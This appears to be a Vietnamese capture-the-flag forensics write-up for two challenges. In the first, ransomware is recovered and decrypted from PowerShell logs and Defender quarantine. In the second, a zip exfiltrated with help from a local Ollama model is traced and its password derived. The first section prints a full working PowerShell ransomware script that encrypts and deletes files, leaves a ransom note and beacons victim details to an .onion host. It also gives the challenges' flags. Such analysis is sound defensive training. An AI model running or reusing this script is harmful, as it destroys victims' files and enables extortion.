# Qfact
## Context
A finance employee's workstation was hit by ransomware. All documents were encrypted and a ransom note was left demanding payment in Bitcoin. The employee recalls opening a file they received via email. IT later removed some Defender exclusions during a security audit, and Defender flagged a suspicious file, but it was quarantined, not preserved on disk. A triage package has been collected. Recover the malicious file, figure out how the encryption works, and decrypt the affected files.
## Writeup
Bài này em thấy sẽ có 2 cách Cách thứ nhất thì check trong log Powershell, vì máy bị tấn công ransomware thì nó đã load command rồi nên chỉ cần check event ID 4104
![image](https://hackmd.io/_uploads/rkeAZwfgXe.png)
```powershell
Creating Scriptblock text (1 of 1):
$ErrorActionPreference='SilentlyContinue';$p='Fx7mK9vL2nQ4wPz!';$d=[Environment]::GetFolderPath('MyDocuments');$kb=[System.Text.Encoding]::UTF8.GetBytes($p.PadRight(32).Substring(0,32));$ivSeed=$env:COMPUTERNAME+$env:USERNAME;$md5=[Security.Cryptography.MD5]::Create();$iv=$md5.ComputeHash([Text.Encoding]::UTF8.GetBytes($ivSeed));gci $d -File -Recurse|%{$c=[IO.File]::ReadAllBytes($_.FullName);$a=[Security.Cryptography.Aes]::Create();$a.Key=$kb;$a.IV=$iv;$a.Mode=0;$a.Padding=2;$e=$a.CreateEncryptor();$enc=$e.TransformFinalBlock($c,0,$c.Length);$of=$_.FullName+'.enc';[IO.File]::WriteAllBytes($of,$enc);ri $_.FullName -Force;$a.Dispose()};$u='LOCK-'+$env:COMPUTERNAME+'-'+$env:USERNAME.Substring(0,2).ToUpper()+'-'+(Get-Date -Format 'yyyyMMdd')+'-7F3A';$n = '======================================================' + [Environment]::NewLine;$n = $n + '          YOUR FILES HAVE BEEN ENCRYPTED' + [Environment]::NewLine;$n = $n + '======================================================' + [Environment]::NewLine + [Environment]::NewLine;$n = $n + 'All important files on this computer have been' + [Environment]::NewLine;$n = $n + 'encrypted with military-grade AES-256 encryption.' + [Environment]::NewLine + [Environment]::NewLine;$n = $n + 'To recover your files, you must pay 0.5 BTC to' + [Environment]::NewLine;$n = $n + 'the following Bitcoin wallet address:' + [Environment]::NewLine + [Environment]::NewLine;$n = $n + '  bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh' + [Environment]::NewLine + [Environment]::NewLine;$n = $n + 'After payment, contact us with your unique ID at:' + [Environment]::NewLine + [Environment]::NewLine;$n = $n + '  http://drkx7fq2cym3oa4rg6mv3wqj5hk2oiq4au.onion/recover' + [Environment]::NewLine + [Environment]::NewLine;$n = $n + 'Your Unique ID: ' + $u + [Environment]::NewLine + [Environment]::NewLine;$n = $n + 'WARNING:' + [Environment]::NewLine;$n = $n + '- Do NOT attempt to decrypt files yourself' + [Environment]::NewLine;$n = $n + '- Do NOT rename or move encrypted files' + [Environment]::NewLine;$n = $n + '- Do NOT contact law enforcement' + [Environment]::NewLine;$n = $n + '- Do NOT shut down this computer' + [Environment]::NewLine + [Environment]::NewLine;$n = $n + 'You have 72 hours. After that, the price doubles.' + [Environment]::NewLine;$n = $n + 'After 7 days, your files will be permanently lost.' + [Environment]::NewLine;$n = $n + '======================================================' + [Environment]::NewLine;$n|Out-File (Join-Path $d 'READ_ME.txt');$dt=[Environment]::GetFolderPath('Desktop');$n|Out-File (Join-Path $dt 'READ_ME.txt');try{$wc=New-Object Net.WebClient;$ivB64=[Convert]::ToBase64String($iv);$wc.DownloadString('http://drkx7fq2cym3oa4rg6mv3wqj5hk2oiq4au.onion/beacon?id='+$env:COMPUTERNAME+'&iv='+$ivB64+'&user='+$env:USERNAME)}catch{}

ScriptBlock ID: e0bfed8a-3685-4366-ae8a-f265a57dcd53
Path: 
```

trong code thì thấy nó mã hóa aes file trong folder MyDocuments với key là 'Fx7mK9vL2nQ4wPz!' mà key aes cần 32 bytes nên cần thêm padding là 16 dấu cách 'Fx7mK9vL2nQ4wPz!                ', iv thì được hash md5 từ ComputerName + Username

lấy Username từ hive SOFTWARE
![image](https://hackmd.io/_uploads/H1PgXPMx7x.png)

lấy ComputerName từ hive SYSTEM
![image](https://hackmd.io/_uploads/HJyLQvzlXx.png)

vậy iv thu được là 
![image](https://hackmd.io/_uploads/SynY7wfxXx.png)
>a31de3916e88f240c2bf08735b965aa9

có $a.Mode=0 nên nó mã hóa = CBC
![image](https://hackmd.io/_uploads/S1XmNwMxXx.png)
cuối cùng giải mã base64 
`BHFlagY{d3f3nd3r_qu4r4nt1n3_r3c0v3ry_2026}`

Còn cách khác đó là làm theo context thôi, xem log Defender 
![image](https://hackmd.io/_uploads/HyVoVvzeXe.png)
Thấy nó block và quarantine file này 
![image](https://hackmd.io/_uploads/ByHAEwzeQl.png)
Quarantine mặc định mã hóa RC4 với key là
![image](https://hackmd.io/_uploads/BJgJmBwfxme.png)
decrypt thì ra recover đc file mà bị Defender quarantine
![image](https://hackmd.io/_uploads/SJR1LDGg7x.png)
tới đây thì làm tương tự như ở trên
# Whisper
## Context 
A company's SOC team received a proxy alert after a developer's Linux workstation attempted to upload an encrypted file to an external file-sharing service. The developer claims they were just testing an AI tool for work. A forensic triage package has been collected from the workstation. Investigate the system, determine what AI tool was installed, what it was used for, and recover the data that was attempted to be exfiltrated.
## Writeup
đối với bài này thì trace từ từ, The developer claims they were just testing an AI tool for work nên em sẽ xem AI nào được cài, khi vào thì thấy folder journal_exports, folder này sẽ audit các hđ trên ws này
![image](https://hackmd.io/_uploads/r1GhUDGemx.png)
Trừ cron của cronjob, ssh, full thì có file journal audit behavior của ollama
![image](https://hackmd.io/_uploads/HJn2UwMgme.png)
và nó là AI model mà developer cài 
![image](https://hackmd.io/_uploads/rJEeDPGg7g.png)
vào home của dev này thì thấy có 1 folder riêng của ollama
![image](https://hackmd.io/_uploads/Hk_7vvzeQg.png)
trong này có file history ghi lại các request mà dev gửi tới AI
![image](https://hackmd.io/_uploads/B1pwDwze7x.png)
từ đây thì thấy dev này muốn tạo file zip từ script python và có password protected, nên em sẽ filter xem file zip nào được tạo và có trong profile của user này
![image](https://hackmd.io/_uploads/SkmBODGxml.png)
Sau khi filter thì chỉ có 1 file zip trong profile của user này thôi nên em cũng suy ra đó là file được tạo từ script python  
![image](https://hackmd.io/_uploads/r1gjuvGeXl.png)
follow theo path và giải nén thì thấy file này chứa password, em có nhập thử password mà dev gửi lên AI nhưng nó kh phải, từ đây thì em nghĩ là phải tìm được script python tạo nên file session.zip này 
![image](https://hackmd.io/_uploads/BJpJqPMe7x.png)
mở file tìm được lên thì thấy nó derive key theo blake2b và lấy 20 byte đầu làm password
![image](https://hackmd.io/_uploads/SyH4qvfxXl.png)
digest size=32 nên size sẽ là 256, gán password mà dev prompt r derive key, lấy 20 ký tự đầu 
![image](https://hackmd.io/_uploads/BkUyhPzeQl.png)
giải nén file zip thì thu được 5 file này
![image](https://hackmd.io/_uploads/ryc-3Dfxme.png)
trong master vault có chứa flag
![image](https://hackmd.io/_uploads/Syds3vGeml.png)
![image](https://hackmd.io/_uploads/B1Gn2PMl7g.png)
>BHFlagY{l0c4l_0ll4m4_llm_f4r3n51c5_2026}
